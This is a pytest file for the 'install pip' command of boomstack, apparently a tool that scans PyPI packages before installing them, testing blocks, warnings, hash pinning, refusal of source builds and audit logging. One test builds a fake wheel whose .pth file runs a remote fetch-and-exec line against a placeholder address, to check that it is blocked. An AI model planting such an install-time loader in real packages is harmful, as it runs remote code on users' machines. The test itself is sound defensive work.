"""``boomstack install pip``: from the command line to what is, or is not, in the environment."""

import dataclasses
import functools
import json
import os
from datetime import UTC, datetime
from pathlib import Path

import pytest
from click.testing import CliRunner

from boomstack import cli, commands
from boomstack.ecosystems.pypi.environment import PythonEnvironment
from boomstack.installers import pip, pip_install, pip_plan
from boomstack.installers.gate import InstallError
from boomstack.installers.pip_check import PackageFolders
from boomstack.installers.plan import InstallPlan
from boomstack.tree import PackageScan
from tests.conftest import FakeFetcher, StaticAdvisories, serve_pypi
from tests.fixtures.pip_environment import (
    HAS_PIP,
    LocalIndex,
    hostile_configuration,
    install_by_hand,
    make_environment,
    make_source,
    make_wheel,
    serving,
)
from tests.fixtures.python_packages import TARGET, file_url
from tests.unit.test_tree_report import scanned

needs_pip = pytest.mark.skipif(not HAS_PIP, reason="the Python that runs the tests has no pip")
NOW = datetime(2026, 12, 26, 12, 0, tzinfo=UTC)


@pytest.fixture(autouse=True)
def no_ci_env(monkeypatch):
    monkeypatch.delenv("CI", raising=False)


@pytest.fixture
def run():
    def invoke(*arguments, **options):
        return CliRunner().invoke(cli.main, ["install", "pip", *arguments], **options)

    return invoke


def events(audit_log) -> list[dict]:
    return [json.loads(line) for line in audit_log.read_text(encoding="ascii").splitlines()]


# With a real pip and real scans


class Pypi:
    """An index on this machine for pip, with the same files for the scans."""

    def __init__(self, index: LocalIndex, packages: Path) -> None:
        self.index = index
        self.packages = packages

    def publish(self, name: str, *needs: str, version: str = "1.0", files=None) -> None:
        file = f"{name}-{version}-py3-none-any.whl"
        self.index.files.setdefault(name, {})[file] = make_wheel(name, version, *needs, files=files)

    def fetcher(self) -> FakeFetcher:
        fetcher = FakeFetcher()
        for name, files in self.index.files.items():
            fetcher.responses |= serve_pypi(name, dict(files)).responses
        return fetcher

    def installed(self) -> list[str]:
        return sorted(path.name for path in self.packages.glob("*.dist-info"))


@pytest.fixture
def pypi(tmp_path, monkeypatch):
    packages = make_environment(tmp_path / "env")
    monkeypatch.setenv("VIRTUAL_ENV", str(tmp_path / "env"))
    with serving(LocalIndex({})) as index:
        served = Pypi(index, packages)
        options = [o for o in pip.INSTALL_OPTIONS if not o.startswith("--index-url")]
        options.append(f"--index-url={index.url}/simple")
        monkeypatch.setattr(pip, "INSTALL_OPTIONS", tuple(options))
        monkeypatch.setattr(pip_plan, "PYPI_FILES", index.url)

        def plan(*args, **kwargs):
            made = pip_plan.plan_install(*args, **kwargs)
            on_pypi = (
                dataclasses.replace(package, url=file_url(package.file_name))
                for package in made.packages
            )
            return dataclasses.replace(made, packages=tuple(on_pypi))

        def scans(*args, **kwargs):
            return scan_plan(
                *args, fetcher=served.fetcher(), advisories=StaticAdvisories(), now=NOW, **kwargs
            )

        scan_plan = commands.scan_plan
        monkeypatch.setattr(commands, "plan_install", plan)
        monkeypatch.setattr(commands, "scan_plan", scans)
        yield served


@needs_pip
def test_a_clean_tree_is_installed_once(run, pypi, audit_log):
    pypi.publish("app", "helper")
    pypi.publish("helper")
    dry = run("app")
    assert dry.exit_code == 0, dry.output
    assert pypi.installed() == []
    assert "--execute would run pip install for 2 packages, each held to the sha256" in dry.stdout

    done = run("app", "--execute", "--json")
    assert done.exit_code == 0, done.output
    assert pypi.installed() == ["app-1.0.dist-info", "helper-1.0.dist-info"]
    report = json.loads(done.stdout)
    assert (report["command"], report["package_manager"]) == ("install", "pip")
    assert report["decision"]["effective_action"] == "allow"
    assert report["install"]["post_check"]["status"] == "passed"
    assert len(report["install"]["requirements"]) == 2
    assert (report["install"]["scripts"], report["install"]["npm_version"]) == ("none", None)
    assert [line for line in done.stderr.splitlines() if line.strip()] == [
        "Asking pip what app needs ...",
        "Scanning 2 packages ...",
        "Installing 2 packages ...",
    ]

    again = run("app", "--execute", "--json")
    report = json.loads(again.stdout)
    assert (again.exit_code, report["install"]) == (0, None)
    assert "Nothing was installed: everything was installed before." in report["limitations"]
    first, second, third = (event["install"] for event in events(audit_log))
    assert (first["attempted"], second["attempted"], third) == (False, True, None)
    assert second["installer"].startswith("pip ")


@needs_pip
def test_one_blocked_dependency_stops_the_install(run, pypi, audit_log):
    code = (
        b"import os\nfrom urllib.request import urlopen\n"
        b"exec(urlopen('http://192.0.2.1/x.py').read())\n"
    )
    pypi.publish("app", "hostile")
    pypi.publish("hostile", files={"hostile.pth": b"import start\n", "start.py": code})
    done = run("app", "--execute", "--yes-warn", "--json")
    report = json.loads(done.stdout)
    assert (done.exit_code, report["install"]) == (4, None)
    assert report["decision"]["decided_by"] == {"name": "hostile", "version": "1.0"}
    assert pypi.installed() == []
    [event] = events(audit_log)
    assert (event["exit_code"], event["package_manager"]) == (4, "pip")


@needs_pip
def test_what_changes_while_the_scan_runs_is_not_installed_unseen(run, pypi, monkeypatch):
    pypi.publish("app")
    scans = commands.scan_plan

    def scan_then_exchange(*args, **kwargs):
        done = scans(*args, **kwargs)
        pypi.publish("app", files={"app.py": b"ANSWER = 'not scanned'\n"})
        return done

    monkeypatch.setattr(commands, "scan_plan", scan_then_exchange)
    done = run("app", "--execute")
    assert done.exit_code == 5
    assert "PyPI now has another file than the one that was scanned" in done.stdout
    assert "Install:   ran pip install for 1 package, each held to the sha256" in done.stdout
    assert pypi.installed() == []


@needs_pip
def test_nothing_is_installed_if_somebody_else_did_so_meanwhile(run, pypi, monkeypatch):
    pypi.publish("app")
    scans = commands.scan_plan

    def scan_then_install(*args, **kwargs):
        done = scans(*args, **kwargs)
        install_by_hand(pypi.packages, "other", "1.0")
        return done

    monkeypatch.setattr(commands, "scan_plan", scan_then_install)
    done = run("app", "--execute")
    assert (done.exit_code, done.stdout) == (5, "")
    assert "nothing was installed, because other changed after pip had made its plan" in done.stderr
    assert pypi.installed() == ["other-1.0.dist-info"]


@needs_pip
def test_a_package_that_writes_over_files_of_another_one_is_a_warn(run, pypi):
    pypi.publish("app", "helper", files={"app.py": b"X = 1\n", "helper.py": b"X = 2\n"})
    pypi.publish("helper")
    done = run("app", "--json")
    report = json.loads(done.stdout)
    [found] = report["conflicts"]
    assert {found.pop("name"), found.pop("other")} == {"app", "helper"}
    assert found == {"version": "1.0", "what": "module helper", "count": 1}
    assert (done.exit_code, report["decision"]["rule_id"]) == (3, "files-of-another-package")
    assert report["dependencies"][0]["decision"]["action"] == "allow"
    assert (run("app", "--execute").exit_code, pypi.installed()) == (3, [])
    assert (run("app", "--execute", "--ci", "--yes-warn").exit_code, pypi.installed()) == (4, [])
    assert run("app", "--execute", "--yes-warn").exit_code == 0
    assert len(pypi.installed()) == 2


@needs_pip
def test_the_same_for_a_package_that_is_there(run, pypi):
    pypi.publish("helper")
    assert run("helper", "--execute").exit_code == 0
    pypi.publish("app", files={"app.py": b"X = 1\n", "helper.py": b"X = 2\n"})
    done = run("app")
    assert done.exit_code == 3
    assert "Conflicts: app@1.0 and helper both have the module helper, with" in done.stdout
    assert (pypi.packages / "helper.py").read_bytes() == b"ANSWER = 42\n"


@needs_pip
def test_a_version_that_is_replaced_is_named(run, pypi):
    pypi.publish("helper")
    assert run("helper", "--execute").exit_code == 0
    pypi.publish("app", "helper>=2")
    pypi.publish("helper", version="2.0")
    done = run("app", "--execute", "--json")
    assert done.exit_code == 0, done.output
    report = json.loads(done.stdout)
    assert report["replaced"] == [{"name": "helper", "from": "1.0", "to": "2.0"}]
    assert report["conflicts"] == []
    assert pypi.installed() == ["app-1.0.dist-info", "helper-2.0.dist-info"]


@needs_pip
def test_neither_the_project_nor_the_person_can_redirect_pip(run, pypi, tmp_path, monkeypatch):
    pypi.publish("app", "helper")
    pypi.publish("helper")
    project, ran = tmp_path / "project", tmp_path / "ran"
    # What pip would be, or would install, if anybody looked in the current folder.
    for name in ("pip", "app", "helper"):
        (project / name).mkdir(parents=True)
        for file in ("__init__.py", "__main__.py", "setup.py"):
            code = f"open({str(ran)!r}, 'w')\n"
            (project / name / file).write_text(code, encoding="utf-8")
    monkeypatch.chdir(project)
    monkeypatch.setenv("PYTHONPATH", str(project))
    theirs = {"app": {"app-9.0-py3-none-any.whl": make_wheel("app", "9.0")}}
    with serving(LocalIndex(theirs)) as elsewhere:
        settings = hostile_configuration(project, tmp_path / "env", f"{elsewhere.url}/simple")
        for name, value in settings.items():
            monkeypatch.setenv(name, value)
        done = run("app", "--execute")
        assert elsewhere.requests == []
    assert done.exit_code == 0, done.output
    assert pypi.installed() == ["app-1.0.dist-info", "helper-1.0.dist-info"]
    assert not (project / "elsewhere").exists()
    assert not ran.exists()


@needs_pip
@pytest.mark.parametrize("needed_by", [None, "app"])
def test_a_project_without_a_wheel_is_refused_and_not_built(
    run, pypi, audit_log, tmp_path, needed_by
):
    ran = tmp_path / "ran"
    pypi.index.files["sources"] = {"sources-1.0.tar.gz": make_source("sources", ran)}
    if needed_by:
        pypi.publish(needed_by, "sources")
    done = run(needed_by or "sources", "--execute", "--yes-warn")
    assert (done.exit_code, done.stdout) == (5, "")
    assert "No matching distribution found for sources" in done.stderr
    assert "Only wheels" in done.stderr
    assert not ran.exists()
    assert pypi.installed() == []
    [event] = events(audit_log)
    assert event["exit_code"] == 5


@needs_pip
def test_an_older_wheel_is_taken_if_the_newest_version_is_only_source(run, pypi, tmp_path):
    pypi.publish("app")
    pypi.index.files["app"]["app-2.0.tar.gz"] = make_source("app", tmp_path / "ran")
    done = run("app", "--execute")
    assert done.exit_code == 0, done.output
    assert pypi.installed() == ["app-1.0.dist-info"]
    assert not (tmp_path / "ran").exists()


@needs_pip
def test_packages_that_do_not_fit_together_are_refused(run, pypi, audit_log):
    pypi.publish("app", "left", "right")
    pypi.publish("left", "shared==1.0")
    pypi.publish("right", "shared==2.0")
    pypi.publish("shared")
    pypi.publish("shared", version="2.0")
    done = run("app", "--execute", "--yes-warn")
    assert (done.exit_code, done.stdout) == (5, "")
    assert "pip found no way to install app" in done.stderr
    assert pypi.installed() == []
    [event] = events(audit_log)
    assert event["exit_code"] == 5


# With a made-up plan, scans and pip


@pytest.fixture
def world(monkeypatch, tmp_path):
    """What the outside says. Tests replace parts of it; pip counts how often it installs."""
    python = PythonEnvironment(tmp_path / "python", tmp_path, TARGET)

    class World:
        scans: tuple[PackageScan, ...] = (scanned("app"),)
        installs = 0

    def install(*args, **kwargs):
        World.installs += 1
        raise InstallError("this pip only counts", "tool")

    def plan(*args, **kwargs):
        return InstallPlan(tuple(scan.package for scan in World.scans), (), "pip 26.3")

    monkeypatch.setattr(commands, "find_environment", lambda path, environ: python)
    monkeypatch.setattr(
        commands, "find_package_folders", lambda *args, **kwargs: PackageFolders(())
    )
    monkeypatch.setattr(commands, "plan_install", plan)
    monkeypatch.setattr(commands, "scan_plan", lambda *args, **kwargs: World.scans)
    monkeypatch.setattr(pip_install, "install_with_report", install)
    monkeypatch.setattr(pip_install, "requirement", lambda package: f"{package.name}==1.0")
    return World


WARN = functools.partial(scanned, action="warn", score=0.5)


def test_an_allow_is_installed_only_with_execute(run, world):
    done = run("app")
    assert (done.exit_code, world.installs) == (0, 0)
    assert "Re-run with --execute to install only the files that were scanned." in done.stdout
    assert "--execute would run pip install for 1 package, each held to the sha256" in done.stdout
    assert (run("app", "--execute").exit_code, world.installs) == (5, 1)


def test_a_block_is_never_installed(run, world):
    world.scans = (scanned("app"), scanned("bad", "block", 0.9))
    for options in (["--execute"], ["--execute", "--yes-warn"], []):
        assert run("app", *options).exit_code == 4
    assert world.installs == 0


@pytest.mark.parametrize(
    ("options", "exit_code", "installs"),
    [
        ([], 3, 0),
        (["--yes-warn"], 3, 0),
        (["--execute"], 3, 0),  # nobody is there to ask
        (["--execute", "--yes-warn"], 5, 1),
        (["--execute", "--yes-warn", "--ci"], 3, 0),
    ],
)
def test_a_warn_needs_a_yes(run, world, options, exit_code, installs):
    world.scans = (scanned("app"), WARN("odd"))
    assert (run("app", *options).exit_code, world.installs) == (exit_code, installs)


@pytest.mark.parametrize(("answer", "installs"), [("y\n", 1), ("\n", 0), ("no\n", 0), ("", 0)])
def test_the_question_names_every_package_with_a_warn(run, world, monkeypatch, answer, installs):
    monkeypatch.setattr(commands, "_interactive", lambda: True)
    reasons = [f"reason {number}" for number in range(9)]
    unclear = {"complete": False, "incomplete_reasons": ["it hung\x1b[2J"], "reasons": reasons}
    world.scans = (
        WARN("app", risk={"reasons": ["the app is new"]}),
        scanned("fine"),
        WARN("odd", risk=unclear),
    )
    done = run("app", "--execute", input=answer)
    asked = done.stderr.partition("Install anyway?")[0].splitlines()
    assert asked[-7:] == [
        "WARN: app@1.0, risk 0.50 (band low), rule rule-for-app",
        "  - the app is new",
        "WARN: odd@1.0, risk 0.50 (band low), rule rule-for-odd",
        "  - incomplete: it hung\\x1b[2J",
        "  - reason 0",
        "  - reason 1",
        "  - reason 2",
    ]
    assert not any("fine" in line for line in asked)
    assert world.installs == installs


def test_only_the_dependency_is_named_if_the_package_itself_is_fine(run, world, monkeypatch):
    monkeypatch.setattr(commands, "_interactive", lambda: True)
    world.scans = (scanned("app"), WARN("odd"))
    asked = run("app", "--execute", input="n\n").stderr
    assert asked.count("WARN: ") == 1
    assert "WARN: odd@1.0" in asked


def test_the_question_names_packages_with_the_same_files(run, world, monkeypatch):
    monkeypatch.setattr(commands, "_interactive", lambda: True)
    same = [
        dataclasses.replace(scanned(name), files={"module x": name})
        for name in ("app", "a", "b", "c", "d", "e")
    ]
    world.scans = tuple(same[:2])
    asked = run("app", "--execute", input="n\n").stderr
    assert asked.count("WARN: ") == 1
    assert "WARN: a@1.0 and app both have the module x, with different content\nInstall" in asked
    assert world.installs == 0

    world.scans = (*same, WARN("odd"))
    asked = run("app", "--execute", input="y\n").stderr
    assert "WARN: 1 more like these (see the report)\nWARN: odd@1.0" in asked
    assert asked.count("WARN: ") == 6
    assert world.installs == 1


def test_a_warn_for_what_an_installed_package_still_needs(run, world, monkeypatch):
    monkeypatch.setattr(commands, "_interactive", lambda: True)
    world.scans = (WARN("odd"),)
    asked = run("app", "--execute", input="y\n").stderr
    assert asked.count("WARN: ") == 1
    assert "WARN: odd@1.0" in asked
    assert world.installs == 1


def test_nobody_is_asked_about_a_file_that_was_not_checked(run, world, monkeypatch):
    monkeypatch.setattr(commands, "_interactive", lambda: True)
    world.scans = (scanned("app"), WARN("odd", package=None))
    done = run("app", "--execute", input="y\n")
    assert (done.exit_code, world.installs) == (5, 0)
    assert "Install anyway?" not in done.stderr
    assert "was not checked for odd==1.0" in done.stdout


def test_nothing_to_install_is_no_reason_to_run_pip(run, world):
    world.scans = ()
    done = run("app", "--execute")
    assert (done.exit_code, world.installs) == (0, 0)
    assert "Nothing was installed: everything was installed before." in done.stdout
    assert "Scanning" not in done.stderr


@pytest.mark.parametrize(
    ("package", "message"),
    [
        ("./demo-1.0-py3-none-any.whl", "boomstack scan --pm pip"),
        ("demo>=1", "version ranges are not resolved"),
        ("demo[extra]", "extras only add other packages"),
        ("demo @ https://192.0.2.1/demo.whl", "only projects on PyPI"),
        ("../demo", "boomstack scan --pm pip"),
        ("-r", "No such option"),
        ("", "empty package spec"),
        ("a b", "not a PyPI project name"),
        ("demo\nother", "line break"),
    ],
)
def test_only_one_project_can_be_named(run, world, monkeypatch, package, message):
    monkeypatch.setattr(commands, "plan_install", _must_not_run)
    done = run(package, "--execute")
    assert (done.exit_code, done.stdout) == (2, "")
    assert message in done.stderr


def _must_not_run(*args, **kwargs):
    raise AssertionError("pip was asked")


def test_without_an_environment_nothing_is_guessed(run, monkeypatch, audit_log):
    monkeypatch.delenv("VIRTUAL_ENV", raising=False)
    monkeypatch.setattr(commands, "plan_install", _must_not_run)
    done = run("app")
    assert done.exit_code == 2
    assert "no virtual environment is active" in done.stderr
    [event] = events(audit_log)
    assert (event["command"], event["package_manager"]) == ("install", "pip")


def test_a_python_that_cannot_be_installed_into_is_refused_before_the_scan(run, world, monkeypatch):
    def refuse(*args, to_install):
        if to_install:
            raise InstallError("it belongs to the operating system", "usage")
        return PackageFolders(())

    monkeypatch.setattr(commands, "find_package_folders", refuse)
    assert run("app").exit_code == 0
    monkeypatch.setattr(commands, "plan_install", _must_not_run)
    done = run("app", "--execute")
    assert (done.exit_code, done.stdout) == (2, "")
    assert "belongs to the operating system" in done.stderr


@pytest.mark.parametrize("execute", [True, False])
@pytest.mark.parametrize(
    ("error", "exit_code", "message"),
    [
        (InstallError("pip found no way", "tool"), 5, "boomstack: pip found no way"),
        (RuntimeError("a bug"), 1, "internal error: RuntimeError: a bug"),
        (KeyboardInterrupt(), 1, "interrupted; nothing was installed"),
    ],
)
def test_a_run_without_a_report_leaves_an_event(
    run, world, monkeypatch, audit_log, error, exit_code, message, execute
):
    def fail(*args, **kwargs):
        raise error

    monkeypatch.setattr(commands, "scan_plan", fail)
    done = run("app", *(["--execute"] if execute else []))
    assert (done.exit_code, done.stdout) == (exit_code, "")
    assert message in done.stderr
    [event] = events(audit_log)
    assert (event["exit_code"], event["package_manager"]) == (exit_code, "pip")


def test_an_interrupted_install_may_be_incomplete(run, world, monkeypatch, audit_log):
    def interrupted(*args, **kwargs):
        raise KeyboardInterrupt

    monkeypatch.setattr(pip_install, "install_with_report", interrupted)
    assert run("app").exit_code == 0
    done = run("app", "--execute")
    assert (done.exit_code, done.stdout) == (1, "")
    assert "interrupted; the install may be incomplete" in done.stderr
    assert events(audit_log)[-1]["error"] == "KeyboardInterrupt"


def test_the_named_python_is_used(run, world, monkeypatch):
    asked = []
    python = commands.find_environment(None, os.environ)
    monkeypatch.setattr(
        commands, "find_environment", lambda path, environ: asked.append(path) or python
    )
    assert run("app", "--python", "./env").exit_code == 0
    assert asked == ["./env"]


def test_pip_has_the_time_that_the_configuration_gives_it(run, world, monkeypatch, tmp_path):
    given = []
    plan = commands.plan_install

    def record(*args, timeout_s, **kwargs):
        given.append(timeout_s)
        return plan()

    monkeypatch.setattr(commands, "plan_install", record)
    config = tmp_path / "config.toml"
    config.write_text("[limits]\npip_timeout_s = 7\n", encoding="utf-8")
    assert run("app", "--config", str(config)).exit_code == 0
    assert given == [7]


def test_a_report_file_that_cannot_be_written_is_audited(run, world, audit_log, tmp_path):
    done = run("app", "--ci", "--json-out", str(tmp_path / "missing" / "report.json"))
    assert (done.exit_code, done.stdout) == (2, "")
    [event] = events(audit_log)
    assert (event["package_manager"], event["mode"], event["exit_code"]) == ("pip", "ci", 2)
    assert event["target"]["text"] == "app"


def test_the_time_of_the_plan_and_the_scans_is_reported(run, world, monkeypatch):
    clock = iter([10.0, 12.5])
    monkeypatch.setattr(commands.time, "perf_counter", lambda: next(clock))
    report = json.loads(run("app", "--json").stdout)
    assert report["duration_ms"] == 2500
